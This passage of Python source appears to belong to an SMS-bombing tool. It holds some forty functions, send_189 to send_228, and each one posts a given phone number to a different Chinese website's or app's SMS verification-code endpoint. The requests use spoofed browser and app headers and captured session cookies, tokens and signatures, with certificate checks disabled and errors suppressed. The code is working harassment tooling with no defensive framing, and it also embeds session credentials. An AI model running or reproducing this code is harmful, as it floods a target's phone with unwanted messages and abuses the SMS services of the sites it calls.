    v12 = {'Host': 'www.panda-home.com', 'Connection': 'keep-alive', 'sec-ch-ua-platform': '"Windows"', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'EagleEye-TraceID': 'b86a13c817911195395941002b6ad1', 'EagleEye-SessionID': 'k8mzRuzytbUuhL9LUz4yl0hd0610', 'X-Requested-With': 'XMLHttpRequest', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'Accept': 'application/json, text/javascript, */*; q=0.01', 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8', 'EagleEye-pAppName': 'dvrfrz58uy@7e11b3f103b6ad1', 'Origin': 'https://www.panda-home.com', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://www.panda-home.com/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'Cookie': 'acw_tc=743e2c3a17911194494832189ea07456942aaf8c8f5b5d31b156d03f7f36c9; ASP.NET_SessionId=od5luhl0buhys5phrsorstwd; __RequestVerificationToken=HGqd18-XPUc4F20rBH_11-KW0EvZ7-adJbTuCLFo7_y1Dx0efE3mn3y09k_ZCRJTmnvaR_YwDF29CsdMdOkefh8pcGKAnsEIsRj_lutyCi81; _ga=GA1.1.524010059.1791119453; Hm_lvt_86ad02a8b3fd7d4512891ae200436725=1791119453; Hm_lpvt_86ad02a8b3fd7d4512891ae200436725=1791119453; HMACCOUNT=0B6E4680703B818E; 53gid2=17361201960002; visitor_type=new; 53gid0=17361201960002; 53gid1=17361201960002; 53revisit=1791119454412; 53kf_72197363_from_host=www.panda-home.com; 53kf_72197363_keyword=https%3A%2F%2Ffofa.info%2F; uuid_53kf_72197363=ab2214dba13790c0b4c12c86294c5ef5; 53kf_72197363_land_page=https%253A%252F%252Fwww.panda-home.com%252F; kf_72197363_land_page_ok=1; 53uvid=1; onliner_zdfq72197363=0; _bl_uid=j5m00uFvtL3u1Ia1y14j233k0Uvk; _gcl_au=1.1.398620665.1791119451.-.-.1791119471.567214091.1791119472.1791119471; _ga_63QRRX0BN4=GS2.1.s1791119453$o1$g1$t1791119523$j60$l0$h0'}
    v15 = {'mobile': phone, 'type': '1'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_189(phone):
    v11 = 'https://xapp.ixingoo.com/xapp/sms/sendCode'
    v12 = {'appVersion': '3.4.3', 'osType': '2', 'phTypeName': 'iPA2375', 'phOSVersion': '14', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'xapp.ixingoo.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.13'}
    v15 = {'userName': phone, 'version': '1.0.0'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_190(phone):
    v11 = 'https://wap.dljngw.cn/ajaxcs/jsonserver.aspx'
    v12 = {'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'wap.dljngw.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'action': 'PostCodeMsg', 'token': 'false', 'phone': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_191(phone):
    v11 = 'https://tingmate.net/api/auth/sms/send'
    v12 = {'host': 'tingmate.net', 'x-platform': 'web', 'sec-ch-ua-platform': '"Windows"', 'x-device-id': '18b276ce-11a6-4791-a53b-3a68dd85df98', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'content-type': 'application/json', 'sec-ch-ua-mobile': '?0', 'accept': '*/*', 'origin': 'https://tingmate.net', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://tingmate.net/player.html', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'priority': 'u=1, i'}
    v15 = {'phone': phone, 'scene': 'register'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_192(phone):
    v11 = 'https://www.douzhihui.co/user/mobile/userInfo/sendSmsCode'
    v12 = {'host': 'www.douzhihui.co', 'sec-ch-ua-platform': '"Windows"', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'content-type': 'application/json', 'sec-ch-ua-mobile': '?0', 'accept': '*/*', 'origin': 'https://www.douzhihui.co', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://www.douzhihui.co/', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'cookie': 'Hm_lvt_7cea0946e811c716e407910a5ba72749=1791118559; Hm_lpvt_7cea0946e811c716e407910a5ba72749=1791118559; HMACCOUNT=0B6E4680703B818E; Hm_lvt_d9c8b87d10717013641458b300c552e4=1791118574; Hm_lpvt_d9c8b87d10717013641458b300c552e4=1791118574', 'priority': 'u=1, i'}
    v15 = {'userAccount': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_193(phone):
    v11 = 'https://app.maogp.com/api/user/login/sendMobileCode'
    v12 = {'X-Client-Type': 'app', 'utc': '8', 'buildTime': '2609041602', 'timezone': '', 'locale': 'zh-Hans', 'version': '1.0.8', 'platform': 'android 14', 'Authorization': 'Bearer null', 'Secret': '0gFQZetATyiPfspSCJ6f7A==', 'uid': '', 'datetime': 'Wed Sep 23 2026 15:20:38 GMT+0800 (CST)', 'X-Locale-Code': '', 'device': 'vivo iPA2375', 'timestamp': '1.790148038736E9', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'app.maogp.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'server_session_41c7c720=7a2bca87b80e71bebc2c35daee0eb922'}
    v15 = {'mobile': phone, 'email': '', 'verifyToken': '', 'event': 'login'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_194(phone):
    v11 = 'http://app.qljkw.net/logistics/api/public/index.php/sendCode'
    v12 = {'loginType': 'app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'app.qljkw.net', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_195(phone):
    v11 = f'https://client.ohplay.airsmartser.com/user/send/message/code?phone={phone}'
    v12 = {'user-agent': 'Dart/3.12 (dart:io)', 'iscache': 'false', 'accept-encoding': 'gzip', 'authorization': '', 'systemversion': '14', 'isdevice': 'false', 'build_flag': 'default', 'devicetype': '1', 'version': '3.3.3', 'host': 'client.ohplay.airsmartser.com', 'dsn': '', 'qt-access-token': ''}
    try:
        requests.post(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_196(phone):
    v11 = 'https://lwspay.luowice.cn/lws/wechatlogin/mobileSend'
    v12 = {'user-agent': 'Dart/3.5 (dart:io)', 'content-type': 'application/json', 'accept-encoding': 'gzip', 'host': 'lwspay.luowice.cn'}
    v15 = {'event': 'register', 'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_197(phone):
    v11 = 'https://api.yeshi.me/yeshi/v1/sms/sendSmsVerify'
    v12 = {'os': '1', 'channel': 'vivo', 'appVersion': '1.3.8', 'Authorization': '', 'deviceId': '4b3b13eb-7eb2-4c09-983c-b217974c6d6b', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'api.yeshi.me', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/5.1.0'}
    v15 = {'bizCode': 'foresightx_login', 'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_198(phone):
    v11 = 'https://api.lt95.com/xhminiapp/sms/send'
    v12 = {'storeid': '91000043', 'platform': 'H5', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'api.lt95.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'server_session_9709625b=298744d515c00cff5bbc680db837765f'}
    v15 = {'mobile': phone, 'event': 'register'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_199(phone):
    v11 = 'https://api.rainnest.chcmall.cn/base/auth_code/send'
    v12 = {'Accept': 'application/json, text/plain, */*', 'platform': 'app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'api.rainnest.chcmall.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'target': phone, 'type': 'login'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_200(phone):
    v11 = 'https://unionhtgl.yitaopu.com/prod-api/sms/code'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json;charset=utf-8', 'Host': 'unionhtgl.yitaopu.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_201(phone):
    v11 = 'https://hz.baoqi56.com/oas-v1/pub-api-config/captcha/send/registration'
    v12 = {'Authorization': '', 'R-Authorization': '', 'Accept': '*/*', 'client': 'Android', 'client-id': '4', 'version': '1.2.6', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'hz.baoqi56.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'HWWAFSESID=73819739b5379f1ace; HWWAFSESTIME=1790239121327'}
    v15 = {'phone': phone, 'templateKey': 'shipper_user_login'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_202(phone):
    v11 = 'https://manager.kanghehealth.com/ncdpSystemService/v1/staff/sendSmsVerifyCode'
    v12 = {'sign': 'd973ddd9a96c7e55380ebdf7adf8ffdc', 'timestamp': '1790239801821', 'version': '2.9.7.251', 'platform': 'android', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'manager.kanghehealth.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.1'}
    v15 = {'phone': phone, 'type': '11'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_203(phone):
    v11 = 'http://www.gpjwgl.cn/appapi/common/sendSmsCode'
    v12 = {'user-agent': 'Dart/3.0 (dart:io)', 'accept-encoding': 'gzip', 'host': 'www.gpjwgl.cn'}
    v24 = {'userId': (None, ''), 'userType': (None, ''), 'mobile': (None, phone), 'type': (None, '022001'), 'timestamp': (None, '1790328245162'), 'sign': (None, '4E61561BDB6F32E1C271E24ADC975DC4')}
    try:
        requests.post(v11, files=v24, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_204(phone):
    v11 = 'https://api.star-spirit.com/uac/auth/v1/common/user/phone/code/get'
    v12 = {'user-agent': 'zhkj-robot/1.0.0', 'accept-encoding': 'gzip', 'x-environment': 'development', 'content-type': 'application/json', 'x-client-id': '', 'x-request-id': '1ccc8170f999470b', 'accept': 'application/json', 'host': 'api.star-spirit.com', 'x-timestamp': '1790566702815', 'x-device-type': 'Mobile', 'x-app-version': '2.1.3', 'x-request-source': 'appstore', 'x-platform': 'Android'}
    v14 = {'phone': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_205(phone):
    v11 = 'https://51bole.net/v1/Sms'
    v12 = {'token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': '51bole.net', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'PHPSESSID=i3h2htbf7g482458vgi15edgj5'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_206(phone):
    v11 = 'http://platform.app.hubeixinglin.com/interfaces/Auth/getCode'
    v12 = {'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'token': '', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'platform.app.hubeixinglin.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone': phone, 'type': 'dynamic'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_207(phone):
    v11 = 'https://api.51jinku.cn/v1/auth/send-code'
    v12 = {'x-vname': '0.2.3', 'x-ak': 'vivo', 'x-vcode': '13', 'x-pt': 'android', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'api.51jinku.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_208(phone):
    v11 = 'https://write.yanxhui.cn/openApi/sms/sendLoginSms'
    v12 = {'version': '1.0.1', 'platform': 'android', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'write.yanxhui.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v14 = {'mobile': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_209(phone):
    v11 = f'http://36.137.89.100:7777/appApi/getSmsCode/{phone}'
    v12 = {'Host': '36.137.89.100:7777', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Model': ': iPA2375', 'systemType': 'Android', 'falseDel': '1', 'userType': 'ordinary_users', 'type': 'Android', 'version': '1.1.2'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_210(phone):
    v11 = 'http://www.zghnzz.cn/api/common/captcha'
    v12 = {'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'version': 'v3', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.zghnzz.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'type': 'register', 'access_token': '36e2f0f231ac9852d70d739a4de14dc2'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_211(phone):
    v11 = 'http://rdm.qlbeoka.com:10001/auth/user/phoneCode'
    v12 = {'source': '1', 'channel': 'beoka', 'versionCode': '115', 'versionName': '1.3.99', 'latitude': '0.0', 'longitude': '0.0', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'rdm.qlbeoka.com:10001', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/5.0.0-alpha.2'}
    v15 = {'phone': phone, 'type': 2}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_212(phone):
    v11 = 'https://bms.tyzsls.com/admin-api/crmplus/distribution/system/user/app/v1/sendCode'
    v12 = {'Authorization': 'Bearer', 'tenant-id': '99', 'token': 'Bearer', 'Content-Type': 'application/json;charset=UTF-8', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'bms.tyzsls.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v14 = {'phone': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_213(phone):
    v11 = 'https://ride.merida-ride.com/timer/openapi/sendCode'
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'appm': 'vivo--iPA2375--14', 'appv': '3', 'token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'ride.merida-ride.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone': phone, 'type': '1'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_214(phone):
    v11 = 'http://120.49.64.139/prod-api/register/code'
    v12 = {'authorization': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json;charset=UTF-8', 'Host': '120.49.64.139', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'username': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_215(phone):
    v11 = 'http://154.64.249.44:8000/api/v1/auth/sms/send-code'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': '154.64.249.44:8000', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_216(phone):
    v11 = 'https://www.green365.cc/mp/user/vcode'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.green365.cc', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'request_id': '9177971926266396', 'token': ''}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_217(phone):
    v11 = 'https://ots.gdgje.com/ots-business/tool/aliSms/sendNewCode'
    v12 = {'Authorization': '', 'ProgramName': 'GUANGBAOAPP', 'version': '1.0', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'ots.gdgje.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'token': 'hbUAQsU8vplroJIpHbkq7Q=='}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_218(phone):
    v11 = 'https://xianxiao.ssap.com.cn/v2/sendCode/send'
    v12 = {'xxclientenvconfig': 'runScience: android;appVersionCode: 121;appVersionName: 2.1.1;sysVersion: android DPD2221_A_14.1.7.31.W10.V000L1', 'user-agent': 'Dart/2.13 (dart:io)', 'accept-encoding': 'gzip', 'host': 'xianxiao.ssap.com.cn'}
    v14 = {'mobile': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_219(phone):
    v11 = 'https://txeprod.llmmwl.com/djb/admin/sendMsg'
    v12 = {'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'token': '', 'Host': 'txeprod.llmmwl.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v14 = {'phone': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_220(phone):
    v11 = 'https://meng-app-api.moeplus.me/client/user/sendSms'
    v12 = {'Authorization': '', 'X-requested-With': 'XMLHttpRequest', 'X-Client-Type': 'app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'meng-app-api.moeplus.me', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phoneNumber': phone, 'type': 2}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_221(phone):
    v11 = 'http://jd.qingdjiuding.com/api.php?method=util.sendSms'
    v12 = {'Accept': 'application/json', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'jd.qingdjiuding.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'PHPSESSID=7fc121bd98d0b5652b64f693d51c1571'}
    v15 = {'phone': phone, 'scene': 'reg'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_222(phone):
    v11 = f'http://www.beautyfox2014.com/meihu/ws/mh/authcode/{phone}'
    v12 = {'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 14; iPA2375 Build/UP1A.231005.007)', 'Host': 'www.beautyfox2014.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_223(phone):
    v11 = 'https://www.luochenge.com/api/sms/send'
    v12 = {'Accept': 'text/json', 'platform': 'App', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'www.luochenge.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'event': 'mobilelogin'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_224(phone):
    v11 = 'https://apis.danke001.com/auth/app/official/sms/send/v1'
    v12 = {'Authorization': '', 'Content-Type': 'application/json', 'Host': 'apis.danke001.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'acw_tc=276b4fc417906826320237944e3db4ffdad859db9ee0d125a63160927e178f', 'User-Agent': 'okhttp/4.9.0'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_225(phone):
    v11 = 'https://dpapi.jiuwei.cloud/app/sendRegisterSms'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'dpapi.jiuwei.cloud', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'data': {'mobile': phone}}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_226(phone):
    v11 = 'https://ameyastore.ameya360.com/main/sendCodeByPhone'
    v12 = {'Authorization': '', 'Accept': '*/*', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'Connection': 'Keep-Alive', 'Charset': 'UTF-8', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'ameyastore.ameya360.com'}
    v15 = {'type': 'register', 'phone': phone, 'areaCode': '86'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_227(phone):
    v11 = 'https://api.tjhuacang.com/api/user/verification-code'
    v12 = {'Authorization': 'Bearer', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'api.tjhuacang.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'mode': 'register'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_228(phone):
    v11 = 'http://gateway.app.xsdwc.cjmxt.cn/api/phone/checkcode'
    v12 = {'headKey': '{"uid":0,"loginKey":"","osType":0,"version":360,"channel":"vivo","imei":"90b6f11d2a5d526d","appCode":"wanlongjia","customerId":88}', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'gateway.app.xsdwc.cjmxt.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.0'}
    v15 = {'number': phone, 'code': '86', 'checkCodeType': '1', 'imei': '90b6f11d2a5d526d'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_229(phone):
    v11 = 'https://apigateway.gaodun.com/passport/api/v1/captcha/send'
